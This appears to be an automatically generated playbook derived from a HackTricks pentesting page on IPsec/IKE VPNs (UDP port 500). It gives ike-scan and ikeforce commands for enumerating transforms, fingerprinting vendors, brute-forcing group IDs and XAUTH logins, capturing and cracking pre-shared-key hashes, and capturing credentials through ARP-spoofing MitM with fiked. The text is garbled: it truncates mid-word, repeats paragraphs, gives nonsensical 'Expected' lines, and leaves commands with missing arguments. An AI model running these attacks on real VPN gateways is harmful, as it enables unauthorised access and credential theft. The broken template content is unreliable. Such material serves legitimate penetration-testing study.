# 500/udp - Pentesting IPsec/IKE VPN

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F3160389FF09EABE`
> Repository: shishirsub10/hacktricks
> Original path: network-services-pentesting/ipsec-ike-vpn-pentesting.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/ipsec-ike-vpn-pentesting.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `hash_cracking`
**Platform:** Unknown
**Difficulty:** 

## Description

IPsec is widely recognized as the principal technology for securing communications between networks (LAN-to-LAN) and from remote users to the network gateway (remote access), serving as the backbone for enterprise VPN solutions. The establishment of a security association (SA) between two points is managed by IKE, which operates under the umbrella of ISAKMP, a protocol designed for the authentication and key exchange. This process unfolds in several phases: Phase 1: A secure channel is created between two endpoints. This is achieved through the use of a Pre-Shared Key (PSK) or certificates, employing either main mode, which involves three pairs of messages, or aggressive mode. Phase 1.5: Tho

## Concept

IPsec is widely recognized as the principal technology for securing communications between networks (LAN-to-LAN) and from remote users to the network gateway (remote access), serving as the backbone for enterprise VPN solutions. The establishment of a security association (SA) between two points is managed by IKE, which operates under the umbrella of ISAKMP, a protocol designed for the authentication and key exchange. This process unfolds in several phases: Phase 1: A secure channel is created between two endpoints. This is achieved through the use of a Pre-Shared Key (PSK) or certificates, employing either main mode, which involves three pairs of messages, or aggressive mode. Phase 1.5: Tho

## Objective

Reproduce the documented solution for 500/udp - Pentesting IPsec/IKE VPN and recover the flag.

## Prerequisites

- Install: pip install 'pyopenssl==17.2.0' #It is old and need this version of the library

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Finding a valid transformation
- Finding a valid transformation** (command 2)
- Finding a valid transformation** (command 3)
- Server fingerprinting

## Tools

nmap, file, hashcat, john, git

## Phases

### analysis: **Finding a valid transformation**

The IPSec configuration can be prepared only to accept one or a few transformations. A transformation is a combination of values. Each transform contains a number of attributes like DES or 3DES as the encryption algorithm, SHA or MD5 as the integrity algorithm, a pre-shared key as the authentication type, Diffie-Hellman 1 or 2 as the key distribution algorithm and 28800 seconds as the lifetime. Then, the first thing that you have to do is to find a valid transformation, so the server will talk t

Documented artifact:
root@bt:~# ike-scan -M {target_ip}
Starting ike-scan 1.9 with 1 hosts (http://www.nta-monitor.com/tools/ike-scan/)
{target_ip}    Main Mode Handshake returned
    HDR=(CKY-R=d90bf054d6b76401)
    SA=(Enc=3DES Hash=SHA1 Group=2:modp1024 Auth=PSK LifeType=Seconds LifeDuration=28800)
    VID=4048b7d56ebce88525e7de7f00d6c2d3c0000000 (IKE Fragmentation)
 
Ending ike-scan 1.9: 1 hosts scanned in 0.015 seconds (65.58 hosts/sec). 1 returned handshake; 0 returned notify

**Expected:** returned handshake; 0 returned notify:_ This means the target is not an IPsec gateway.

### analysis: **Finding a valid transformation** (command 2)

The IPSec configuration can be prepared only to accept one or a few transformations. A transformation is a combination of values. Each transform contains a number of attributes like DES or 3DES as the encryption algorithm, SHA or MD5 as the integrity algorithm, a pre-shared key as the authentication type, Diffie-Hellman 1 or 2 as the key distribution algorithm and 28800 seconds as the lifetime. Then, the first thing that you have to do is to find a valid transformation, so the server will talk t

```bash
for ENC in 1 2 3 4 5 6 7/128 7/192 7/256 8; do for HASH in 1 2 3 4 5 6; do for AUTH in 1 2 3 4 5 6 7 8 64221 64222 64223 64224 65001 65002 65003 65004 65005 65006 65007 65008 65009 65010; do for GROUP in 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18; do echo "--trans=$ENC,$HASH,$AUTH,$GROUP" >> ike-dict.txt ;done ;done ;done ;done
```

**Expected:** returned handshake; 0 returned notify:_ This means the target is not an IPsec gateway.

### analysis: **Finding a valid transformation** (command 3)

The IPSec configuration can be prepared only to accept one or a few transformations. A transformation is a combination of values. Each transform contains a number of attributes like DES or 3DES as the encryption algorithm, SHA or MD5 as the integrity algorithm, a pre-shared key as the authentication type, Diffie-Hellman 1 or 2 as the key distribution algorithm and 28800 seconds as the lifetime. Then, the first thing that you have to do is to find a valid transformation, so the server will talk t

```bash
while read line; do (echo "Valid trans found: $line" && sudo ike-scan -M $line ) | grep -B14 "1 returned handshake" | grep "Valid trans found" ; done < ike-dict.txt
```

**Expected:** returned handshake; 0 returned notify:_ This means the target is not an IPsec gateway.

### analysis: Server fingerprinting

Then, you can use ike-scan to try to discover the vendor of the device. The tool send an initial proposal and stops replaying. Then, it will analyze the time difference between the received messages from the server and the matching response pattern, the pentester can successfully fingerprint the VPN gateway vendor. More over, some VPN servers will use the optional Vendor ID (VID) payload with IKE. Specify the valid transformation if needed (using --trans) If IKE discover which is the vendor it w

Documented artifact:
root@bt:~# ike-scan -M --showbackoff {target_ip}
Starting ike-scan 1.9 with 1 hosts (http://www.nta-monitor.com/tools/ike-scan/)
{target_ip}    Main Mode Handshake returned
    HDR=(CKY-R=4f3ec84731e2214a)
    SA=(Enc=3DES Hash=SHA1 Group=2:modp1024 Auth=PSK LifeType=Seconds LifeDuration=28800)
    VID=4048b7d56ebce88525e7de7f00d6c2d3c0000000 (IKE Fragmentation)
 
IKE Backoff Patterns:
 
IP Address       No.  Recv time            Delta Time
{target_ip}    1    1322286031.744904    0.000000
{target_ip}    2    1322286039.745081    8.000177
{target_ip}    3    1322286047.745989    8.000908
{target_ip}    4    1322286055.746972    8.000983
{target_ip}    Implementation guess: Cisco VPN Concentrator
 
Ending ike-scan 1.9: 1 hosts scanned in 84.080 seconds (0.01 hosts/sec). 1 returned handshake; 0 returned notify

### recon: Bruteforcing ID with ike-scan

First of all try to make a request with a fake ID trying to gather the hash ("-P"): If no hash is returned, then probably this method of brute forcing will work. If some hash is returned, this means that a fake hash is going to be sent back for a fake ID, so this method won't be reliable to brute-force the ID. For example, a fake hash could be returned (this happens in modern versions): But if as I have said, no hash is returned, then you should try to brute-force common group names using ike-sc

```bash
ike-scan -P -M -A -n fakeID
```

**Expected:** returned, then probably this method of brute forcing will work.

### recon: Bruteforcing ID with ike-scan (command 2)

First of all try to make a request with a fake ID trying to gather the hash ("-P"): If no hash is returned, then probably this method of brute forcing will work. If some hash is returned, this means that a fake hash is going to be sent back for a fake ID, so this method won't be reliable to brute-force the ID. For example, a fake hash could be returned (this happens in modern versions): But if as I have said, no hash is returned, then you should try to brute-force common group names using ike-sc

```bash
while read line; do (echo "Found ID: $line" && sudo ike-scan -M -A -n $line ) | grep -B14 "1 returned handshake" | grep "Found ID:"; done < /usr/share/wordlists/external/SecLists/Miscellaneous/ike-groupid.txt
```

**Expected:** returned, then probably this method of brute forcing will work.

### exploitation: Bruteforcing ID with ikeforce

ikeforce.py is a tool that can be used to brute force IDs also. This tool will try to exploit different vulnerabilities that could be used to distinguish between a valid and a non-valid ID (could have false positives and false negatives, that is why I prefer to use the ike-scan method if possible). By default ikeforce will send at the beginning some random ids to check the behaviour of the server and determinate the tactic to use. The first method is to brute-force the group names by searching f

```bash
git clone https://github.com/SpiderLabs/ikeforce.git
pip install 'pyopenssl==17.2.0' #It is old and need this version of the library
```

### exploitation: Bruteforcing ID with ikeforce (command 2)

ikeforce.py is a tool that can be used to brute force IDs also. This tool will try to exploit different vulnerabilities that could be used to distinguish between a valid and a non-valid ID (could have false positives and false negatives, that is why I prefer to use the ike-scan method if possible). By default ikeforce will send at the beginning some random ids to check the behaviour of the server and determinate the tactic to use. The first method is to brute-force the group names by searching f

```bash
./ikeforce.py  -e -w ./wordlists/groupnames.dic
```

### analysis: Capturing & cracking the hash

Finally, If you have found a valid transformation and the group name and if the aggressive mode is allowed, then you can very easily grab the crackable hash: The hash will be saved inside _hash.txt_. You can use psk-crack, john (using ikescan2john.py) and hashcat to crack the hash:

```bash
ike-scan -M -A -n  --pskcrack=hash.txt  #If aggressive mode is supported and you know the id, you can get the hash of the passwor
```

### analysis: Capturing & cracking the hash (command 2)

Finally, If you have found a valid transformation and the group name and if the aggressive mode is allowed, then you can very easily grab the crackable hash: The hash will be saved inside _hash.txt_. You can use psk-crack, john (using ikescan2john.py) and hashcat to crack the hash:

```bash
psk-crack -d  psk.txt
```

### analysis: Local network MitM to capture credentials

So you can capture the data of the login using _fiked_ and see if there is any default username (You need to redirect IKE traffic to fiked for sniffing, which can be done with the help of ARP spoofing, more info). Fiked will act as a VPN endpoint and will capture the XAuth credentials: Also, using IPSec try to make a MitM attack and block all traffic to port 500, if the IPSec tunnel cannot be established maybe the traffic will be sent in clear.

```bash
fiked -g  -k testgroup:secretkey -l output.txt -d
```

### exploitation: Brute-forcing XAUTH username ad password with ikeforce

To brute force the XAUTH (when you know a valid group name id and the psk) you can use a username or list of usernames and a list o passwords: This way, ikeforce will try to connect using each combination of username:password. If you found one or several valid transforms just use them like in the previous steps.

```bash
./ikeforce.py  -b -i  -u  -k  -w  [-s 1]
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `network-services-pentesting/ipsec-ike-vpn-pentesting.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/ipsec-ike-vpn-pentesting.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
